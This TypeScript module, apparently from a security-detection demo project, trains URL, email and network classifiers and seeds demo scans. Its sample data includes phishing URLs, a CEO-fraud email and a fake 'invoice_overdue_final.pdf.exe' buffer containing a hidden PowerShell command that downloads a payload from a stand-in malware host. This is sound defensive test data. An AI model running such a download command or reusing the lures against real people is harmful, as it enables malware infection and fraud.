import fs from 'node:fs';
import path from 'node:path';
import { db } from './database.ts';
import { analyzeEmail, trainEmailModel } from './modules/emailDetector.ts';
import { analyzeFileBuffer } from './modules/fileAnalyzer.ts';
import { analyzeNetworkCsv, trainNetworkModel } from './modules/networkDetector.ts';
import { classifyAndRecordScan } from './modules/threatClassifier.ts';
import { analyzeUrl, trainUrlModel } from './modules/urlDetector.ts';

export function trainAllModels() {
  const urlMetrics = trainUrlModel();
  const emailMetrics = trainEmailModel();
  const networkMetrics = trainNetworkModel();
  return { urlMetrics, emailMetrics, networkMetrics };
}

export function purgeDemoBaselineScans() {
  const demoRows = db.prepare(`SELECT scan_type, source_scan_id, threat_record_id FROM scan_history WHERE is_demo = 1`).all() as Array<{
    scan_type: string;
    source_scan_id: number;
    threat_record_id: number | null;
  }>;
  for (const row of demoRows) {
    if (row.threat_record_id) {
      db.prepare(`DELETE FROM security_alerts WHERE threat_record_id = ?`).run(row.threat_record_id);
      db.prepare(`DELETE FROM threat_records WHERE id = ?`).run(row.threat_record_id);
    }
    if (row.scan_type === 'url') db.prepare(`DELETE FROM url_scans WHERE id = ?`).run(row.source_scan_id);
    else if (row.scan_type === 'email') db.prepare(`DELETE FROM email_scans WHERE id = ?`).run(row.source_scan_id);
    else if (row.scan_type === 'file') db.prepare(`DELETE FROM file_scans WHERE id = ?`).run(row.source_scan_id);
    else if (row.scan_type === 'network') db.prepare(`DELETE FROM network_scans WHERE id = ?`).run(row.source_scan_id);
  }
  db.prepare(`DELETE FROM scan_history WHERE is_demo = 1`).run();
  db.prepare(`DELETE FROM threat_records WHERE is_demo = 1`).run();
  db.prepare(`DELETE FROM url_scans WHERE user_id IS NULL`).run();
  db.prepare(`DELETE FROM email_scans WHERE user_id IS NULL`).run();
  db.prepare(`DELETE FROM file_scans WHERE user_id IS NULL`).run();
  db.prepare(`DELETE FROM network_scans WHERE user_id IS NULL`).run();
  db.prepare(`DELETE FROM security_alerts WHERE threat_record_id IS NULL`).run();
}

export function seedDemoBaselineScansIfEmpty() {
  const existing = db.prepare(`SELECT COUNT(*) as cnt FROM scan_history`).get() as { cnt: number };
  if (existing.cnt > 0) return;

  // Run realistic demonstration inputs through the REAL backend detectors
  const urlSamples = [
    { url: 'http://secure-login.paypal.account-verify.xyz/update/billing', daysAgo: 6 },
    { url: 'https://www.nist.gov/cyberframework', daysAgo: 5 },
    { url: 'http://185.220.101.14/banking/confirm-identity?token=893123', daysAgo: 3 },
    { url: 'https://appleid.apple.com.verify-account-now.top/signin', daysAgo: 1 },
    { url: 'https://github.com/torvalds/linux', daysAgo: 0 },
  ];

  for (const s of urlSamples) {
    const res = analyzeUrl(s.url);
    const ins = db.prepare(`
      INSERT INTO url_scans (user_id, url, verdict, risk_score, confidence, indicators_json, features_json, explanation, created_at)
      VALUES (NULL, ?, ?, ?, ?, ?, ?, ?, datetime('now', ?))
    `).run(
      res.url,
      res.verdict,
      res.riskScore,
      res.confidence,
      JSON.stringify(res.indicators),
      JSON.stringify(res.features),
      res.explanation,
      `-${s.daysAgo} days`
    );
    const rec = classifyAndRecordScan({
      userId: null,
      scanType: 'url',
      sourceScanId: Number(ins.lastInsertRowid),
      targetLabel: res.url,
      verdict: res.verdict,
      riskScore: res.riskScore,
      confidence: res.confidence,
      detectionSource: 'URL Random Forest Classifier (demo)',
      indicators: res.indicators,
      explanation: res.explanation,
      isDemo: 1,
    });
    db.prepare(`UPDATE threat_records SET created_at = datetime('now', ?) WHERE id = ?`).run(`-${s.daysAgo} days`, rec.threatRecordId);
    db.prepare(`UPDATE scan_history SET created_at = datetime('now', ?) WHERE threat_record_id = ?`).run(`-${s.daysAgo} days`, rec.threatRecordId);
    if (rec.alertId) {
      db.prepare(`UPDATE security_alerts SET created_at = datetime('now', ?) WHERE id = ?`).run(`-${s.daysAgo} days`, rec.alertId);
    }
  }

  const emailSamples = [
    {
      subject: 'URGENT: Account suspended within 24 hours',
      sender: 'security@paypal-verify-now.xyz',
      body: 'We detected unauthorized access. Verify your password and credit card immediately at http://secure-login.paypal.account-verify.xyz/update',
      daysAgo: 4,
    },
    {
      subject: 'Quarterly engineering architecture review',
      sender: 'sarah.patel@university.edu',
      body: 'Reminder that our final-year capstone design review is scheduled for Thursday at 2:00 PM in Room 304. Please bring updated system diagrams.',
      daysAgo: 2,
    },
    {
      subject: 'Immediate wire transfer request from CEO',
      sender: 'ceo.office.urgent@gmail.com',
      body: 'Are you at your desk? Process an urgent wire transfer of $18,500 right now. Do not call me and keep this confidential.',
      daysAgo: 0,
    },
  ];

  for (const e of emailSamples) {
    const res = analyzeEmail({ subject: e.subject, sender: e.sender, body: e.body, sourceType: 'paste' });
    const ins = db.prepare(`
      INSERT INTO email_scans (user_id, subject, sender, reply_to, body_excerpt, source_type, verdict, risk_score, confidence, indicators_json, extracted_urls_json, explanation, created_at)
      VALUES (NULL, ?, ?, '', ?, 'paste', ?, ?, ?, ?, ?, ?, datetime('now', ?))
    `).run(
      res.subject,
      res.sender,
      res.bodyExcerpt,
      res.verdict,
      res.riskScore,
      res.confidence,
      JSON.stringify(res.indicators),
      JSON.stringify(res.extractedUrls),
      res.explanation,
      `-${e.daysAgo} days`
    );
    const rec = classifyAndRecordScan({
      userId: null,
      scanType: 'email',
      sourceScanId: Number(ins.lastInsertRowid),
      targetLabel: `${res.subject} <${res.sender}>`,
      verdict: res.verdict,
      riskScore: res.riskScore,
      confidence: res.confidence,
      detectionSource: 'TF-IDF + Logistic Regression (demo)',
      indicators: res.indicators,
      explanation: res.explanation,
      isDemo: 1,
    });
    db.prepare(`UPDATE threat_records SET created_at = datetime('now', ?) WHERE id = ?`).run(`-${e.daysAgo} days`, rec.threatRecordId);
    db.prepare(`UPDATE scan_history SET created_at = datetime('now', ?) WHERE threat_record_id = ?`).run(`-${e.daysAgo} days`, rec.threatRecordId);
    if (rec.alertId) {
      db.prepare(`UPDATE security_alerts SET created_at = datetime('now', ?) WHERE id = ?`).run(`-${e.daysAgo} days`, rec.alertId);
    }
  }

  // Two static file samples analyzed in memory
  const fileSamples = [
    {
      name: 'security_policy_2026.txt',
      buf: Buffer.from('Internal Security Policy Document. Enable MFA on all privileged accounts and review audit logs weekly.'),
      mime: 'text/plain',
      daysAgo: 5,
    },
    {
      name: 'invoice_overdue_final.pdf.exe',
      buf: Buffer.concat([
        Buffer.from([0x4d, 0x5a, 0x90, 0x00]),
        Buffer.from('powershell -enc -nop -w hidden Invoke-WebRequest http://malware-drop.xyz/payload.ps1'),
      ]),
      mime: 'application/octet-stream',
      daysAgo: 2,
    },
  ];

  for (const f of fileSamples) {
    const res = analyzeFileBuffer({ originalName: f.name, buffer: f.buf, mimeType: f.mime });
    const ins = db.prepare(`
      INSERT INTO file_scans (user_id, filename, extension, detected_type, file_size, sha256_hash, entropy, verdict, risk_score, indicators_json, metadata_json, explanation, created_at)
      VALUES (NULL, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, datetime('now', ?))
    `).run(
      res.filename,
      res.extension,
      res.detectedType,
      res.fileSize,
      res.sha256Hash,
      res.entropy,
      res.verdict,
      res.riskScore,
      JSON.stringify(res.indicators),
      JSON.stringify(res.metadata),
      res.explanation,
      `-${f.daysAgo} days`
    );
    const rec = classifyAndRecordScan({
      userId: null,
      scanType: 'file',
      sourceScanId: Number(ins.lastInsertRowid),
      targetLabel: res.filename,
      verdict: res.verdict,
      riskScore: res.riskScore,
      confidence: 88,
      detectionSource: 'Static Binary & Metadata Analyzer',
      indicators: res.indicators,
      explanation: res.explanation,
      isDemo: 1,
    });
    db.prepare(`UPDATE threat_records SET created_at = datetime('now', ?) WHERE id = ?`).run(`-${f.daysAgo} days`, rec.threatRecordId);
    db.prepare(`UPDATE scan_history SET created_at = datetime('now', ?) WHERE threat_record_id = ?`).run(`-${f.daysAgo} days`, rec.threatRecordId);
    if (rec.alertId) {
      db.prepare(`UPDATE security_alerts SET created_at = datetime('now', ?) WHERE id = ?`).run(`-${f.daysAgo} days`, rec.alertId);
    }
  }

  // One network sample scan run against data/network_traffic_sample.csv
  try {
    const sampleCsv = fs.readFileSync(path.resolve(process.cwd(), 'data', 'network_traffic_sample.csv'), 'utf-8');
    const net = analyzeNetworkCsv(sampleCsv, 'network_traffic_sample.csv (demo baseline)');
    const ins = db.prepare(`
      INSERT INTO network_scans (user_id, dataset_name, total_records, normal_count, suspicious_count, anomaly_count, verdict, risk_score, records_json, summary_json, explanation, created_at)
      VALUES (NULL, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, datetime('now', '-1 days'))
    `).run(
      net.datasetName,
      net.totalRecords,
      net.normalCount,
      net.suspiciousCount,
      net.anomalyCount,
      net.verdict,
      net.riskScore,
      JSON.stringify(net.records),
      JSON.stringify(net.summary),
      net.explanation
    );
    const rec = classifyAndRecordScan({
      userId: null,
      scanType: 'network',
      sourceScanId: Number(ins.lastInsertRowid),
      targetLabel: net.datasetName,
      verdict: net.verdict,
      riskScore: net.riskScore,
      confidence: Number((net.summary.maxAnomalyScore * 100).toFixed(1)),
      detectionSource: 'Isolation Forest (60 Trees, demo)',
      indicators: [
        `${net.anomalyCount} anomalous flow(s) out of ${net.totalRecords} records`,
        `Max anomaly score: ${net.summary.maxAnomalyScore}`,
      ],
      explanation: net.explanation,
      isDemo: 1,
    });
    db.prepare(`UPDATE threat_records SET created_at = datetime('now', '-1 days') WHERE id = ?`).run(rec.threatRecordId);
    db.prepare(`UPDATE scan_history SET created_at = datetime('now', '-1 days') WHERE threat_record_id = ?`).run(rec.threatRecordId);
    if (rec.alertId) {
      db.prepare(`UPDATE security_alerts SET created_at = datetime('now', '-1 days') WHERE id = ?`).run(rec.alertId);
    }
  } catch {
    // Non-fatal if sample missing
  }
}
